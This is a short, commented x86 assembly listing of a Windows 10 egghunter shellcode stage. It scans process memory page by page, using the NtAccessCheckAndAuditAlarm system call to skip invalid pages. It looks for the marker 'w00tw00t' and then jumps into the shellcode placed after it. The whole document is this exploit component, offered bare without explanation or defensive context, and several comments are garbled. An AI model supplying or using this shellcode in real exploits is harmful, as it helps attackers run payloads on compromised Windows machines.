# EggHunter_x86
start:
loop_inc_page:
    or dx, 0x0fff 						# EDX #DX# = last page adderess memory   
loop_inc_one:
    inc edx							# EDX = last page address memory + 1
loop_check:
    push edx							# Save to stack last page address memory
    push 0x2  							# Save to stack system call number
    pop eax 							# Extraction to stack call NtAccessCheckAndAuditAlarm
	xor eax, eax						# EAX = 0
	add ax, 0x01c6						# Save EAX reg 0x01C6 to windows 10
    int 0x2e							# Call to interrupt procedure 
    cmp al, 05 							# (ACCESS_VIOLATION) al = EAX 32 bit
    pop edx							# Extraction to stack last page address memory
loop_check_valid:
    je loop_inc_page					 
is_egg:
    mov eax, 0x74303077  					# Load egg (w00t in this example) to eax
    mov edi, edx						# Save to edi reg edx = page memory
    scasd							# Check string for a doubleword EAX = w00t(ASCI) != edi = page memory
    jnz loop_inc_one 
    scasd							# Dubble check w00tw00t ASCI
    jnz loop_inc_one						# Else ACCESS_VIOLATION == 5 (ZF Flag)
matched:
    jmp edi							# Jump EggHunter -> Shellcode 
